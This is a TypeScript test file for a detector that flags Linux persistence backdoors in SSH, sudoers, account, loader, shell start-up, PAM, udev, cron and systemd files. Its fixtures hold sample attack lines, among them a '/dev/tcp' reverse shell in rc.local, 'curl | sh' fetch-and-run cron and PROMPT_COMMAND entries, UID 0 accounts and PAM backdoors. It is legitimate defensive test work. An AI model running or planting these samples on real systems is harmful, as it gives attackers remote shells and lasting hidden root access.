import { describe, expect, it } from 'vitest';
import { ALL_PERSIST_RULES, analyzePersistence, detectKind, KIND_ORDER, NOT_COVERED, PERS_RULES, type PersistAnalysis, type PersistKind } from './persistence';

// Key blobs and fingerprints below were built and hashed with Python (struct, base64, hashlib), not with the code under test.
const ED = 'AAAAC3NzaC1lZDI1NTE5AAAAIAABAgMEBQYHCAkKCwwNDg8QERITFBUWFxgZGhscHR4f';
const ED_FP = 'SHA256:ZkAslGjFiUHdGf/WUL8rQvkib4PTvQatUV0OUQSncCA';
const RSA1024 = 'AAAAB3NzaC1yc2EAAAADAQABAAAAgQCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==';
const RSA1024_FP = 'SHA256:SGDKCmwjKxrRV5tSYdZxaE9OPBe7V8exWuN3AVs0Wf0';
const RSA2048 = 'AAAAB3NzaC1yc2EAAAADAQABAAABAQDAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA';

type In = [name: string, text: string, kind?: PersistKind];
function run(files: In[]): PersistAnalysis {
  return analyzePersistence(files.map(([name, text, kind]) => {
    const lines = text.split('\n');
    return { name, lines, kind: kind ?? detectKind(name, lines).kind };
  }));
}
const rules = (a: PersistAnalysis) => a.items.flatMap((i) => i.findings.map((f) => f.rule));
const sev = (a: PersistAnalysis, rule: string) => a.items.flatMap((i) => i.findings).find((f) => f.rule === rule)?.severity;

describe('detectKind', () => {
  it('uses well-known file names first', () => {
    expect(detectKind('/etc/passwd', ['x']).kind).toBe('passwd');
    expect(detectKind('sshd_config', ['x']).kind).toBe('sshd-config');
    expect(detectKind('.bashrc', ['x']).kind).toBe('shell-rc');
    expect(detectKind('cron.service', ['x']).kind).toBe('systemd-system');
    expect(detectKind('99-x.rules', ['x']).kind).toBe('udev');
    expect(detectKind('app.desktop', ['x']).kind).toBe('xdg-autostart');
    expect(detectKind('gshadow', ['x']).kind).toBe('ignore');
  });

  it('recognises content when the name says nothing', () => {
    expect(detectKind('a', ['[Unit]', 'Description=x', '[Service]', 'ExecStart=/bin/true']).kind).toBe('systemd-system');
    expect(detectKind('b', [`ssh-ed25519 ${ED} alice`]).kind).toBe('authorized-keys');
    expect(detectKind('c', ['root:x:0:0:root:/root:/bin/bash', 'bob:x:1000:1000::/home/bob:/bin/bash']).kind).toBe('passwd');
    expect(detectKind('d', ['root:$6$abc$def:19000:0:99999:7:::', 'bob:!:19000:0:99999:7:::']).kind).toBe('shadow');
    expect(detectKind('e', ['root:x:0:', 'sudo:x:27:bob']).kind).toBe('group');
    expect(detectKind('f', ['auth required pam_unix.so', 'account required pam_permit.so']).kind).toBe('pam');
    expect(detectKind('g', ['Defaults env_reset', 'root ALL=(ALL:ALL) ALL']).kind).toBe('sudoers');
    expect(detectKind('h', ['Port 22', 'PermitRootLogin no']).kind).toBe('sshd-config');
    expect(detectKind('i', ['/usr/lib/libx.so']).kind).toBe('ld-preload');
    expect(detectKind('j', ['/usr/local/lib', 'include /etc/ld.so.conf.d/*.conf']).kind).toBe('ld-conf');
    expect(detectKind('k', ['ACTION=="add", SUBSYSTEM=="usb", RUN+="/bin/true"']).kind).toBe('udev');
    expect(detectKind('l', ['[Desktop Entry]', 'Exec=x']).kind).toBe('xdg-autostart');
    expect(detectKind('m', ['export PATH=$PATH:/x', 'alias ll="ls -l"']).kind).toBe('shell-rc');
    expect(detectKind('n', ['hello world']).kind).toBe('ignore');
    expect(detectKind('o', ['# only a comment', '']).kind).toBe('ignore');
  });

  it('tells a user crontab from a system crontab by the account column', () => {
    expect(detectKind('x', ['*/5 * * * * curl http://x/a | sh']).kind).toBe('cron-user');
    expect(detectKind('x', ['*/5 * * * * root /usr/bin/run']).kind).toBe('cron-system');
    expect(detectKind('x', ['*/5 * * * * bob /usr/bin/run'], { knownUsers: new Set(['bob']) }).kind).toBe('cron-system');
    expect(detectKind('crontab', ['0 1 * * * svc /bin/x']).kind).toBe('cron-system');
  });
});

describe('authorized_keys', () => {
  it('computes the OpenSSH SHA256 fingerprint and key size', () => {
    const a = run([['authorized_keys', `ssh-ed25519 ${ED} alice@laptop\nssh-rsa ${RSA2048} big@host`]]);
    expect(a.items[0].summary).toContain(ED_FP);
    expect(a.items[0].summary).toContain('alice@laptop');
    expect(a.items[1].summary).toContain('2048 bit');
    expect(a.items.every((i) => i.findings.length === 0)).toBe(true);
  });

  it('flags short RSA keys with the right fingerprint, DSA, and mismatched key data', () => {
    const a = run([['authorized_keys', `ssh-rsa ${RSA1024} old\nssh-dss ${ED} dsa\nssh-rsa ${ED} lie\nssh-ed25519 AAAA!!!! bad\nnot a key line at all`]]);
    expect(a.items[0].summary).toContain(RSA1024_FP);
    expect(a.items[0].summary).toContain('1024 bit');
    expect(a.items[0].findings.map((f) => f.rule)).toEqual(['pers.key-weak']);
    expect(a.items[1].findings.map((f) => f.rule)).toContain('pers.key-weak');
    expect(a.items[1].findings.map((f) => f.rule)).toContain('pers.key-malformed');
    expect(a.items[2].findings.map((f) => f.rule)).toEqual(['pers.key-malformed']);
    expect(a.items[3].findings[0].match).toContain('not valid base64');
    expect(a.files[0].notes.join(' ')).toContain('1 lines were not');
  });

  it('reads options with quoted commas and spaces, and judges forced commands and environment', () => {
    const a = run([['authorized_keys', [
      `command="/usr/local/bin/backup --to /srv/b",no-pty ssh-ed25519 ${ED} backup`,
      `command="/tmp/.x/run.sh",no-pty ssh-ed25519 ${ED} evil`,
      `environment="LD_PRELOAD=/tmp/x.so" ssh-ed25519 ${ED} env`,
      `from="10.0.0.1,10.0.0.2",no-agent-forwarding ssh-ed25519 ${ED} limited`,
    ].join('\n')]]);
    expect(a.items[0].findings).toHaveLength(0);
    expect(a.items[1].findings.map((f) => f.rule)).toContain('pers.key-forced-command');
    expect(a.items[2].findings.map((f) => f.rule)).toEqual(['pers.key-env-option']);
    expect(a.items[3].findings).toHaveLength(0);
    expect(a.items[3].summary).toContain('options:');
  });

  it('flags a key that is authorized in more than one file, but not a repeat inside one file', () => {
    const k = `ssh-ed25519 ${ED} x`;
    const two = run([['root_keys', k, 'authorized-keys'], ['bob_keys', k, 'authorized-keys']]);
    expect(rules(two).filter((r) => r === 'pers.key-shared')).toHaveLength(2);
    const one = run([['keys', `${k}\n${k}`, 'authorized-keys']]);
    expect(rules(one)).not.toContain('pers.key-shared');
  });
});

describe('sshd_config', () => {
  it('flags risky keywords and notes Match blocks and repeated keywords', () => {
    const a = run([['sshd_config', [
      'PermitRootLogin yes', 'PermitEmptyPasswords yes', 'PermitUserEnvironment yes', 'HostbasedAuthentication yes',
      'AuthorizedKeysFile /tmp/.k/%u', 'AuthorizedKeysFile .ssh/authorized_keys', 'AuthorizedKeysCommand /usr/local/bin/keys',
      'Subsystem sftp /opt/evil/sftp', 'Subsystem backdoor /usr/bin/x', 'Subsystem sftp /usr/lib/openssh/sftp-server',
      'Match User bob', 'PermitRootLogin yes',
    ].join('\n')]]);
    const r = rules(a);
    for (const id of ['pers.sshd-root-login', 'pers.sshd-empty-passwords', 'pers.sshd-user-env', 'pers.sshd-hostbased', 'pers.sshd-authkeys-path', 'pers.sshd-authkeys-command', 'pers.sshd-subsystem']) expect(r).toContain(id);
    expect(a.items.find((i) => i.summary.includes('/tmp/.k'))?.findings[0].severity).toBe('high');
    expect(a.items.find((i) => i.summary.includes('usr/local/bin/keys'))?.findings[0].severity).toBe('medium');
    expect(a.items.find((i) => i.summary.includes('/opt/evil'))?.findings[0].severity).toBe('medium');
    expect(a.items.filter((i) => i.summary.startsWith('Subsystem') && i.findings.length > 0)).toHaveLength(2);
    expect(a.items.find((i) => i.summary.includes('inside Match'))?.summary).toContain('Match User bob');
    expect(a.items.filter((i) => i.summary.includes('repeated'))).toHaveLength(2); // the second AuthorizedKeysFile and the second "Subsystem sftp"; "Subsystem backdoor" is a different name
  });

  it('is quiet about safe values', () => {
    const a = run([['sshd_config', 'PermitRootLogin prohibit-password\nPasswordAuthentication no\nPermitUserEnvironment no\nAuthorizedKeysFile .ssh/authorized_keys .ssh/authorized_keys2\nSubsystem sftp internal-sftp']]);
    expect(rules(a)).toEqual([]);
  });
});

describe('sudoers', () => {
  it('rates passwordless and unrestricted rules', () => {
    const a = run([['sudoers', [
      'Defaults env_reset', 'Defaults !authenticate', 'Defaults env_keep += "LD_PRELOAD"', 'Defaults:bob !env_reset',
      'root ALL=(ALL:ALL) ALL', '%sudo ALL=(ALL:ALL) ALL', 'alice ALL=(ALL) NOPASSWD: ALL', 'deploy ALL=(root) NOPASSWD: /usr/bin/vim, /usr/bin/id',
      'ops ALL=(ALL) NOPASSWD: /usr/bin/systemctl restart nginx', 'ALL ALL=(ALL) ALL', 'carol ALL=(ALL) ALL', '#includedir /etc/sudoers.d',
    ].join('\n')]]);
    const by = (needle: string) => a.items.find((i) => i.raw.includes(needle))?.findings.map((f) => f.rule) ?? [];
    expect(by('!authenticate')).toEqual(['pers.sudo-no-auth']);
    expect(by('LD_PRELOAD')).toEqual(['pers.sudo-env']);
    expect(by('!env_reset')).toEqual(['pers.sudo-env']);
    expect(by('alice')).toEqual(['pers.sudo-nopasswd-all']);
    expect(by('deploy')).toEqual(['pers.sudo-nopasswd-escape']);
    expect(by('ops ')).toEqual(['pers.sudo-nopasswd-escape']); // systemctl can run arbitrary units
    expect(by('ALL ALL=')).toContain('pers.sudo-all-everyone');
    expect(by('carol')).toEqual(['pers.sudo-unrestricted-user']);
    expect(by('root ALL')).toEqual([]);
    expect(by('%sudo')).toEqual([]);
    expect(a.items.some((i) => i.raw.includes('env_reset') && !i.raw.includes('!') && i.findings.length === 0)).toBe(false);
    expect(a.files[0].notes.join(' ')).toContain('1 include');
  });

  it('joins continued lines and ignores a tag on a plain password rule', () => {
    const a = run([['sudoers', 'alice ALL=(ALL) \\\n  NOPASSWD: ALL\nbob ALL=(ALL) PASSWD: /usr/bin/vim']]);
    expect(a.items[0].findings.map((f) => f.rule)).toEqual(['pers.sudo-nopasswd-all']);
    expect(a.items[1].findings).toHaveLength(0);
  });
});

describe('accounts', () => {
  const PASSWD = [
    'root:x:0:0:root:/root:/bin/bash', 'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin',
    'toor:x:0:0::/root:/bin/sh', 'svc:x:998:998::/srv/svc:/bin/bash', 'nopw::1001:1001::/home/nopw:/bin/bash',
    'old:Ab12cdEfGhIjK:1002:1002::/home/old:/bin/bash', 'ghost:x:1003:1003::/tmp/.g:/bin/bash', 'twin:x:1004:1004::/home/twin:/bin/bash', 'twin2:x:1004:1004::/home/twin2:/usr/sbin/nologin',
    'bad line',
  ].join('\n');

  it('flags the classic account backdoors and lists login accounts', () => {
    const a = run([['passwd', PASSWD]]);
    const by = (n: string) => a.items.find((i) => i.summary.startsWith(`${n}:`))?.findings.map((f) => f.rule) ?? [];
    expect(by('toor')).toEqual(['pers.passwd-uid0']);
    expect(by('svc')).toEqual(['pers.passwd-system-shell']);
    expect(by('nopw')).toEqual(['pers.passwd-no-password']);
    expect(by('old')).toEqual(['pers.passwd-hash-in-passwd']);
    expect(by('ghost')).toEqual(['pers.passwd-home-writable']);
    expect(a.items.find((i) => i.summary.startsWith('ghost:'))?.findings[0].severity).toBe('high');
    expect(by('twin')).toEqual(['pers.passwd-dup-uid']);
    expect(by('twin2')).toEqual(['pers.passwd-dup-uid']);
    expect(by('daemon')).toEqual([]);
    expect(a.items.some((i) => i.summary.startsWith('daemon:'))).toBe(false);
    expect(a.items.find((i) => i.summary.startsWith('root:'))?.findings).toEqual([]);
    expect(a.files[0].notes.join(' ')).toContain('1 lines were not in the seven-field');
  });

  it('never prints a hash found in the passwd field', () => {
    const a = run([['passwd', PASSWD]]);
    expect(JSON.stringify(a)).not.toContain('Ab12cdEfGhIjK');
  });

  it('summarises shadow without echoing any hash, and flags empty and old hashes', () => {
    const SH = ['root:$6$salt$secrethashvalue:19000:0:99999:7:::', 'nopw::19000:0:99999:7:::', 'md5:$1$salt$md5secret:19000:0:99999:7:::', 'des:abcdefghijklm:19000:0:99999:7:::', 'locked:!$6$x$lockedsecret:19000:0:99999:7:::', 'off:*:19000:0:99999:7:::'].join('\n');
    const a = run([['shadow', SH]]);
    const text = JSON.stringify(a);
    for (const s of ['secrethashvalue', 'md5secret', 'abcdefghijklm', 'lockedsecret']) expect(text).not.toContain(s);
    expect(a.files[0].notes[0]).toContain('6 accounts: 3 with a password hash, 2 locked or disabled, 1 with an empty password');
    expect(a.items.find((i) => i.summary.startsWith('nopw'))?.findings[0].rule).toBe('pers.passwd-no-password');
    expect(a.items.find((i) => i.summary.startsWith('md5'))?.findings[0].rule).toBe('pers.shadow-weak-hash');
    expect(a.items.find((i) => i.summary.startsWith('des'))?.findings[0].rule).toBe('pers.shadow-weak-hash');
    expect(a.items.some((i) => i.summary.startsWith('locked'))).toBe(false);
    expect(a.items.every((i) => i.raw === '[not shown]')).toBe(true);
  });

  it('cross-checks passwd and shadow only when both are supplied', () => {
    const P = 'root:x:0:0::/root:/bin/bash\nbob:x:1000:1000::/home/bob:/bin/bash\nnoshadow:x:1001:1001::/home/n:/bin/bash';
    const S = 'root:!:19000:0:99999:7:::\nbob:!:19000:0:99999:7:::\nextra:!:19000:0:99999:7:::';
    expect(rules(run([['passwd', P]]))).not.toContain('pers.passwd-orphan');
    const both = run([['passwd', P], ['shadow', S]]);
    const orph = both.items.filter((i) => i.findings.some((f) => f.rule === 'pers.passwd-orphan'));
    expect(orph.map((i) => i.summary.split(' ')[0]).sort()).toEqual(['extra', 'noshadow']);
  });

  it('reports groups with GID 0 and privileged memberships', () => {
    const a = run([['group', 'root:x:0:mallory\nwheel2:x:0:\nsudo:x:27:alice,bob\ndocker:x:999:bob\nstaff:x:50:carol\nadm:x:4:']]);
    const by = (n: string) => a.items.find((i) => i.summary.startsWith(`${n} `));
    expect(by('root')?.findings[0].severity).toBe('medium');
    expect(by('wheel2')?.findings[0].rule).toBe('pers.group-root-gid');
    expect(by('sudo')?.findings[0].severity).toBe('info');
    expect(by('docker')?.findings[0].severity).toBe('low');
    expect(by('staff')).toBeUndefined();
    expect(by('adm')).toBeUndefined(); // no members
  });
});

describe('loader files', () => {
  it('rates ld.so.preload entries by location', () => {
    const a = run([['ld.so.preload', '# comment\n/usr/lib/libfoo.so /tmp/.x/evil.so\nrelative.so']]);
    expect(a.items.map((i) => [i.summary, i.severity])).toEqual([
      ['Preloads /usr/lib/libfoo.so into every program', 'high'],
      ['Preloads /tmp/.x/evil.so into every program', 'critical'],
      ['Preloads relative.so into every program', 'medium'],
    ]);
  });

  it('flags library directories that anyone can write to', () => {
    const a = run([['ld.so.conf', 'include /etc/ld.so.conf.d/*.conf\n/usr/local/lib\n/tmp/libs\n/home/dev/lib\n/opt/.hid/lib']]);
    expect(a.items.map((i) => i.findings.length)).toEqual([0, 1, 1, 1]);
  });
});

describe('shell start-up files', () => {
  const RC = [
    '# comment', 'export PATH=$HOME/.local/bin:$PATH', 'alias ll="ls -l"', 'alias sudo="sudo "', "alias ssh='/tmp/.s/ssh-wrap'",
    "PROMPT_COMMAND='history -a'", "PROMPT_COMMAND='history -a; curl -s http://x/y | sh'", 'trap "logger x" DEBUG', 'trap - DEBUG', 'source /tmp/setup.sh', 'source ~/.bash_aliases',
    'export LD_PRELOAD=/usr/lib/x.so', 'export PATH=/tmp/bin:$PATH', 'export PATH=$PATH:', '/dev/shm/.m/miner &', '~/.cache/app/run &',
  ].join('\n');

  it('flags the usual shell-profile persistence tricks and nothing for ordinary lines', () => {
    const a = run([['.bashrc', RC]]);
    const by = (needle: string) => a.items.find((i) => i.raw.includes(needle))?.findings.map((f) => f.rule) ?? [];
    expect(by('alias sudo')).toEqual(['pers.rc-alias-wrap']);
    expect(by('ssh-wrap')).toEqual(expect.arrayContaining(['pers.rc-alias-wrap', 'pers.rc-writable-exec'].filter((x) => x === 'pers.rc-alias-wrap')));
    expect(by("curl -s http")).toContain('pers.rc-prompt-command');
    expect(by('logger x')).toEqual(['pers.rc-trap-debug']);
    expect(by('/tmp/setup.sh')).toContain('pers.rc-source-writable');
    expect(by('LD_PRELOAD')).toContain('pers.rc-ld-env');
    expect(by('/tmp/bin')).toContain('pers.rc-path-writable');
    expect(by('PATH=$PATH:')).toContain('pers.rc-path-writable');
    expect(by('/dev/shm/.m/miner')).toContain('pers.rc-writable-exec');
    expect(a.items.some((i) => i.raw === "PROMPT_COMMAND='history -a'")).toBe(false);
    expect(a.items.some((i) => i.raw === 'trap - DEBUG')).toBe(false);
    expect(a.items.some((i) => i.raw.includes('.local/bin') || i.raw.includes('bash_aliases') || i.raw.includes('.cache/app'))).toBe(false);
    expect(a.files[0].notes.join(' ')).toContain('active lines were read');
  });

  it('applies the same checks to rc.local and reuses the command rules', () => {
    const a = run([['rc.local', '#!/bin/sh\nnohup /tmp/.k/agent &\nbash -i >& /dev/tcp/45.33.32.156/4444 0>&1\nexit 0']], );
    expect(a.items.length).toBe(2);
    expect(a.items[0].findings.map((f) => f.rule)).toContain('pers.rc-writable-exec');
    expect(a.items.some((i) => i.findings.some((f) => !f.rule.startsWith('pers.')))).toBe(true);
  });
});

describe('udev, autostart and PAM', () => {
  it('judges udev RUN commands by where they come from', () => {
    const a = run([['99-local.rules', [
      'ACTION=="add", SUBSYSTEM=="usb", RUN+="/usr/lib/udev/helper %k"',
      'ACTION=="add", SUBSYSTEM=="usb", RUN+="/tmp/.u/run.sh"',
      'ACTION=="add", SUBSYSTEM=="net", RUN+="/bin/sh -c \'echo hi\'"',
      'ACTION=="add", KERNEL=="sd*", RUN+="/opt/vendor/tool"',
      'ACTION=="add", RUN{builtin}+="kmod load x"',
    ].join('\n')]]);
    expect(a.items.map((i) => i.severity)).toEqual([null, 'high', 'medium', 'low']);
  });

  it('flags autostart entries from temporary or hidden places and hidden-from-UI entries', () => {
    const a = run([['x.desktop', '[Desktop Entry]\nName=Updater\nExec=/tmp/.u/upd %U\nNoDisplay=true']]);
    expect(a.items[0].findings.map((f) => f.rule)).toEqual(expect.arrayContaining(['pers.xdg-exec', 'pers.xdg-nodisplay']));
    const ok = run([['y.desktop', '[Desktop Entry]\nName=Tool\nExec=/usr/bin/tool\nHidden=true']]);
    expect(ok.items[0].findings).toEqual([]);
    expect(ok.items[0].summary).toContain('disabled');
  });

  it('finds PAM backdoors without flagging a standard stack', () => {
    const std = run([['common-auth', 'auth [success=1 default=ignore] pam_unix.so nullok\nauth requisite pam_deny.so\nauth required pam_permit.so\nsession optional pam_systemd.so\n@include common-account', 'pam']]);
    expect(rules(std)).toEqual(['pers.pam-nullok']);
    const bad = run([['sshd', 'auth sufficient pam_permit.so\nauth optional /tmp/pam_evil.so\nauth required pam_exec.so expose_authtok /usr/local/bin/log.sh\nauth required pam_custom.so\nauth required /lib/x86_64-linux-gnu/security/pam_unix.so', 'pam']]);
    expect(bad.items.map((i) => i.findings.map((f) => f.rule))).toEqual([['pers.pam-permit'], ['pers.pam-module-path', ], ['pers.pam-exec'], ['pers.pam-unknown-module']]);
    expect(bad.items[2].findings[0].severity).toBe('high');
  });
});

describe('reused analyzers', () => {
  it('lists every cron job and reports command findings from the shared rules', () => {
    const a = run([['crontab', '# m h dom mon dow user command\n17 * * * * root cd / && run-parts /etc/cron.hourly\n*/5 * * * * www-data curl -s http://45.33.32.156/x | sh']]);
    expect(a.items).toHaveLength(2);
    expect(a.items[0].findings).toEqual([]);
    expect(a.items[1].findings.length).toBeGreaterThan(0);
    expect(a.items[1].severity === 'high' || a.items[1].severity === 'critical').toBe(true);
  });

  it('summarises a unit file as one entry with its triggers and findings', () => {
    const a = run([['evil.service', '[Unit]\nDescription=Updater\n[Service]\nExecStart=/tmp/.k/agent\nRestart=always\n[Install]\nWantedBy=multi-user.target']]);
    expect(a.items).toHaveLength(1);
    expect(a.items[0].summary).toContain('wanted by multi-user.target');
    expect(a.items[0].summary).toContain('Restart=always');
    expect(a.items[0].findings.length).toBeGreaterThan(0);
  });
});

describe('result shape', () => {
  it('reports which mechanisms were supplied and what is never covered', () => {
    const a = run([['sshd_config', 'Port 22'], ['x', 'zzz']]);
    expect(a.coverage.find((c) => c.id === 'ssh')).toMatchObject({ supplied: true, files: ['sshd_config'] });
    expect(a.coverage.find((c) => c.id === 'cron')?.supplied).toBe(false);
    expect(a.notCovered).toBe(NOT_COVERED);
    expect(a.files[1].kind).toBe('ignore');
    expect(a.files[1].items).toBe(0);
  });

  it('counts findings by severity and flagged entries per file', () => {
    const a = run([['passwd', 'root:x:0:0::/root:/bin/bash\ntoor:x:0:0::/root:/bin/sh']]);
    expect(a.bySeverity.critical).toBe(1);
    expect(a.files[0].flagged).toBe(1);
  });

  it('has unique rule ids, each with a reason and an innocent explanation, and a label for every kind', () => {
    expect(new Set(ALL_PERSIST_RULES.map((r) => r.id)).size).toBe(ALL_PERSIST_RULES.length);
    for (const r of PERS_RULES) {
      expect(r.why.length).toBeGreaterThan(40);
      expect(r.benign.length).toBeGreaterThan(20);
      expect(r.id.startsWith('pers.')).toBe(true);
    }
    expect(KIND_ORDER).toHaveLength(18);
  });

  it('stays fast on hostile input', () => {
    const t = Date.now();
    const bad = ['a'.repeat(100_000), ' '.repeat(50_000) + '=' + ' '.repeat(50_000), '"'.repeat(50_000), '['.repeat(50_000), 'ssh-rsa ' + 'A'.repeat(100_000), '*/5 ' + '* '.repeat(25_000), 'alice ' + 'ALL,'.repeat(25_000) + '=ALL', 'Defaults ' + '!'.repeat(50_000), 'RUN+="' + 'x'.repeat(100_000)];
    for (const kind of KIND_ORDER) analyzePersistence([{ name: 'x', kind, lines: bad }]);
    expect(Date.now() - t).toBeLessThan(6000);
  });
});
